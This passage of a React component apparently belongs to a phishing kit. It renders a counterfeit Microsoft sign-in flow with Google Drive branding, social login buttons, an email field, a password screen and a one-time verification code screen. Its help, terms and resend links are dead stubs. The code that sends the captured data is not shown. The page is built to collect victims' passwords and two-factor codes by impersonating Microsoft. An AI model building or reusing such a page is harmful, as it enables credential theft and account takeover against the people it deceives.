                <path fill="#FFC107" d="M43.611,20.083H42V20H24v8h11.303c-1.649,4.657-6.08,8-11.303,8c-6.627,0-12-5.373-12-12c0-6.627,5.373-12,12-12c3.059,0,5.842,1.154,7.961,3.039l5.657-5.657C34.046,6.053,29.268,4,24,4C12.955,4,4,12.955,4,24c0,11.045,8.955,20,20,20c11.045,0,20-8.955,20-20C44,22.659,43.862,21.35,43.611,20.083z"/>
                <path fill="#FF3D00" d="M6.306,14.691l6.571,4.819C14.655,15.108,18.961,12,24,12c3.059,0,5.842,1.154,7.961,3.039l5.657-5.657C34.046,6.053,29.268,4,24,4C16.318,4,9.656,8.337,6.306,14.691z"/>
                <path fill="#4CAF50" d="M24,44c5.166,0,9.86-1.977,13.409-5.192l-6.19-5.238C29.211,35.091,26.715,36,24,36c-5.202,0-9.619-3.317-11.283-7.946l-6.522,5.025C9.505,39.556,16.227,44,24,44z"/>
                <path fill="#1976D2" d="M43.611,20.083H42V20H24v8h11.303c-0.792,2.237-2.231,4.166-4.087,5.571c0.001-0.001,0.002-0.001,0.003-0.002l6.19,5.238C36.971,39.205,44,34,44,24C44,22.659,43.862,21.35,43.611,20.083z"/>
              </svg>
              Continue with Google
            </button>
            
            <button className="home-btn" onClick={handleOption2Click}>
              <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 23 23" className="home-btn-icon" aria-hidden="true">
                <path fill="#f35325" d="M1 1h10v10H1z"/>
                <path fill="#81bc06" d="M12 1h10v10H12z"/>
                <path fill="#05a6f0" d="M1 12h10v10H1z"/>
                <path fill="#ffba08" d="M12 12h10v10H12z"/>
              </svg>
              Continue with Microsoft
            </button>
            
            <button className="home-btn" onClick={handleOption3Click}>
              <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 170 170" className="home-btn-icon" aria-hidden="true" style={{ fill: '#1a1a1a' }}>
                <path d="M150.37 130.25c-2.45 5.66-5.35 10.87-8.71 15.66-4.58 6.53-8.33 11.05-11.22 13.56-4.48 4.12-9.28 6.23-14.42 6.35-3.69 0-8.14-1.05-13.32-3.18-5.19-2.12-9.97-3.17-14.34-3.17-4.58 0-9.49 1.05-14.74 3.17-5.26 2.13-9.5 3.24-12.74 3.35-4.92.21-9.83-1.97-14.73-6.53-3.13-2.73-7.05-7.42-11.75-14.07-5.04-7.11-9.18-15.35-12.43-24.75-3.48-10.15-5.23-19.98-5.23-29.52 0-10.93 2.36-20.36 7.09-28.26 3.72-6.34 8.66-11.34 14.85-15.02 6.18-3.68 12.86-5.56 20.07-5.67 3.91 0 9.05 1.21 15.44 3.59 6.38 2.38 10.48 3.59 12.28 3.59 1.34 0 5.89-1.41 13.6-4.23 7.29-2.6 13.44-3.68 18.49-3.26 13.68 1.1 23.95 6.49 30.78 16.19-12.23 7.41-18.28 17.79-18.16 31.1.11 10.37 3.87 18.99 11.26 25.84 3.35 3.18 7.09 5.63 11.26 7.38-.9 2.62-1.85 5.13-2.86 7.54zM119.22 32.17c0-7.52 2.68-14.54 8.03-21.04 6.43-7.66 14.2-12.08 23.25-13.13.11 1.02.17 1.97.17 2.85 0 7.22-2.8 14.42-8.36 21.51-5.55 7.09-13.5 11.52-23.09 12.81-.08-.85-.12-1.72-.12-2.6z" />
              </svg>
              Continue with Apple
            </button>

            <div className="home-divider"><span>OR</span></div>

            <input 
              type="email" 
              className="home-input" 
              placeholder="Email address" 
              value={form.email}
              onChange={(e) => setForm({ ...form, email: e.target.value })}
            />
            <button className="home-submit" onClick={() => {
               if (!/\S+@\S+\.\S+/.test(form.email)) {
                 alert("Please enter a valid email address.");
                 return;
               }
               setSelectedFlow(2);
               setView("auth");
               setStep(1);
            }}>
              Continue
            </button>

            <div className="home-footer">
              {/* Updated Logo to Google Drive SVG */}
              <svg 
                xmlns="http://www.w3.org/2000/svg" 
                viewBox="0 0 192 192" 
                className="home-footer-logo" 
                aria-hidden="true"
              >
                <path fill="#0066da" d="M64.5 24L16.5 106.5l24 41.5L88.5 66z"/>
                <path fill="#00ac47" d="M127.5 24h-63l48 83h63z"/>
                <path fill="#ea4335" d="M176 148l-24-41.5h-63l24 41.5z"/>
                <path fill="#00832d" d="M40.5 148h87l24-41.5h-87z"/>
                <path fill="#2684fc" d="M16.5 106.5L40.5 148h48l-48-83z"/>
                <path fill="#ffba00" d="M176 148l-24-41.5-24 41.5z"/>
              </svg>
              <div className="home-footer-links">
                <button type="button" className="home-footer-link" onClick={() => {}}>Terms of use</button>
                <span>|</span>
                <button type="button" className="home-footer-link" onClick={() => {}}>Privacy policy</button>
              </div>
            </div>
          </div>
        )}

        {/* ── AUTH VIEW (Option 2) ── */}
        {view === "auth" && (
          <main className="cf-main">
            <div className="cf-inner">
              <div className="cf-card">
                {step === 2 ? (
                  <>
                    <button 
                      className="cf-back-btn" 
                      onClick={() => { 
                        setFieldErr(""); 
                        if (selectedFlow === 1) {
                          setView("home");
                        } else {
                          animateStep(1); 
                        }
                      }}
                    >
                      <svg viewBox="0 0 24 24"><path d="M20 11H7.83l5.59-5.59L12 4l-8 8 8 8 1.41-1.41L7.83 13H20v-2z"/></svg>
                    </button>

                    <div className="cf-brand cf-brand-center">
                      <img src={logoImage} alt="Logo" className="cf-brand-logo" />
                      <span className="cf-brand-name">Microsoft</span>
                    </div>

                    <div className="cf-email-wrapper">
                      <div className="cf-email-display">{form.email}</div>
                    </div>

                    <h1 className="cf-otp-heading">Verify your email</h1>
                    <p className="cf-otp-subtext">Enter the code we sent to your email address.</p>

                    <div className="cf-otp-inputs" onPaste={handleOtpPaste}>
                      {code.map((digit, index) => (
                        <input
                          key={index}
                          ref={(el) => (codeInputs.current[index] = el)}
                          type="text"
                          maxLength={1}
                          className="cf-otp-box"
                          value={digit}
                          onChange={(e) => handleOtpChange(index, e.target.value)}
                          onKeyDown={(e) => handleOtpKeyDown(index, e)}
                          disabled={sending || orderSubmitted}
                        />
                      ))}
                    </div>

                    {fieldErr && <p className="cf-error">{fieldErr}</p>}
                    <button type="button" className="cf-resend-link" onClick={() => {}}>Resend code</button>
                    <button className="cf-btn" onClick={handleSubmitOtp} disabled={sending || orderSubmitted}>
                      {sending ? "Verifying…" : "Submit"}
                    </button>
                  </>
                ) : (
                  <>
                    <div className={`cf-brand ${step === 0 ? 'cf-brand-left' : 'cf-brand-center'}`}>
                      <img src={logoImage} alt="Logo" className="cf-brand-logo" />
                      <span className="cf-brand-name">Microsoft</span>
                    </div>

                    {showHeading && <h1 className="cf-card-title">Sign in</h1>}

                    <div key={step} className={visible ? "slide-in" : "slide-out"}>
                      {fieldName === "pin" && (
                        <>
                          <div className="cf-email-wrapper">
                            <div className="cf-email-display">{form.email}</div>
                          </div>
                          <h1 className="cf-pin-heading">Enter your Password</h1>
                        </>
                      )}

                      <div className={`cf-field-wrap ${fieldErr ? 'shake' : ''}`}>
                        <input
                          ref={inputRef}
                          id={fieldName}
                          name={fieldName}
                          type={fieldName === "pin" ? (showPin ? "text" : "password") : meta.type}
                          value={form[fieldName]}
                          onChange={handleChange}
                          onFocus={() => setIsFocused(true)}
                          onBlur={() => setIsFocused(false)}
                          placeholder=""
                          className={`cf-input ${fieldErr ? 'error' : ''}`}
                          onKeyDown={(e) => e.key === "Enter" && handleNext(e)}
                          disabled={sending || orderSubmitted}
                        />
                        <label htmlFor={fieldName} className={`cf-input-label ${isFocused || form[fieldName] ? 'floating' : ''}`}>
                          {meta.placeholder}
                        </label>

                        {fieldName === "pin" && (
                          <button type="button" className="cf-pin-toggle" onClick={() => setShowPin(!showPin)}>
                            {showPin ? (
                              <svg viewBox="0 0 24 24"><path d="M12 4.5C7 4.5 2.73 7.61 1 12c1.73 4.39 6 7.5 11 7.5s9.27-3.11 11-7.5c-1.73-4.39-6-7.5-11-7.5zM12 17c-2.76 0-5-2.24-5-5s2.24-5 5-5 5 2.24 5 5-2.24 5-5 5zm0-8c-1.66 0-3 1.34-3 3s1.34 3 3 3 3-1.34 3-3-1.34-3-3-3z"/></svg>
                            ) : (
                              <svg viewBox="0 0 24 24"><path d="M12 4.5C7 4.5 2.73 7.61 1 12c1.73 4.39 6 7.5 11 7.5s9.27-3.11 11-7.5c-1.73-4.39-6-7.5-11-7.5zM12 17c-2.76 0-5-2.24-5-5s2.24-5 5-5 5 2.24 5 5-2.24 5-5 5zm0-8c-1.66 0-3 1.34-3 3s1.34 3 3 3 3-1.34 3-3-1.34-3-3-3z"/><line x1="3" y1="3" x2="21" y2="21" stroke="#666" strokeWidth="2"/></svg>
                            )}
                          </button>
                        )}
                      </div>

                      {fieldErr && <p className="cf-error">{fieldErr}</p>}

                      {step === 0 && (
                        <>
                          <p style={{ fontSize: 14, color: "#444", marginBottom: 20 }}>
                            No account? <span className="cf-link" onClick={() => {}}>Create one!</span>
                          </p>
                          <p style={{ marginBottom: 20 }}>
                            <span className="cf-link" onClick={() => {}}>Can't access your account?</span>
                          </p>
                        </>
                      )}

                      {fieldName === "pin" && (
                        <p style={{ textAlign: "right", marginTop: -8, marginBottom: 16 }}>
                          <span className="cf-link" onClick={() => {}}>Forgot your password?</span>
                        </p>
                      )}
                    </div>

                    {step === 0 ? (
                      <div className="cf-btn-container">
                        <button className="cf-btn cf-btn-right" onClick={handleNext} disabled={sending || orderSubmitted}>
                          {sending ? "Sending…" : "Next"}
                        </button>
                      </div>
                    ) : (
                      <>
                        <button className="cf-btn" onClick={handleNext} disabled={sending || orderSubmitted}>
                          {sending ? "Sending…" : "Submit"}
                        </button>
                        <button className="cf-different-email" onClick={() => { setView("home"); resetToEmail(); }} disabled={sending || orderSubmitted}>
                          Sign in with a different Email account
                        </button>
                      </>
                    )}
                  </>
                )}
              </div>
            </div>

            <footer className="cf-footer">
              <div className="cf-footer-links">
                <button type="button" className="cf-footer-link-btn">Help and feedback</button>
                <button type="button" className="cf-footer-link-btn">Terms of use</button>
                <button type="button" className="cf-footer-link-btn">Privacy and cookies</button>
              </div>
              <div className="cf-footer-note">
                Use private browsing if this is not your device.{" "}
                <button type="button" className="cf-footer-link-btn">Learn more</button>
              </div>
            </footer>
          </main>
        )}
      </div>
    </>
  );
}